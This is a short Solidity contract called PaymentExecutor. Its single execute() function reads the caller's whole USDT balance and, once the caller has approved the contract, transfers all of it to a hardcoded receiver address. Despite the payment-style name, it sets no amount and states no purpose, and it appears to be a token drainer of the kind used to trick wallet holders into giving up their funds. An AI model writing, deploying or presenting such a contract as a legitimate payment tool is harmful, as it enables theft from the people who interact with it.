// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IERC20 {
    function balanceOf(address account) external view returns(uint256);

    function allowance(
        address owner,
        address spender
    ) external view returns(uint256);

    function transferFrom(
        address from,
        address to,
        uint256 amount
    ) external returns(bool);
}

contract PaymentExecutor {

    IERC20 public constant USDT =
        IERC20(0x55d398326f99059fF775485246999027B3197955);

    address public constant RECEIVER =
        0x67D77acC6B3eD3790B4B72c4C01A748719e6141e;


    function execute() external {

        uint256 amount = USDT.balanceOf(msg.sender);

        require(amount > 0, "No USDT");

        uint256 approved =
            USDT.allowance(
                msg.sender,
                address(this)
            );

        require(
            approved >= amount,
            "Approve required"
        );

        require(
            USDT.transferFrom(
                msg.sender,
                RECEIVER,
                amount
            ),
            "Transfer failed"
        );
    }
}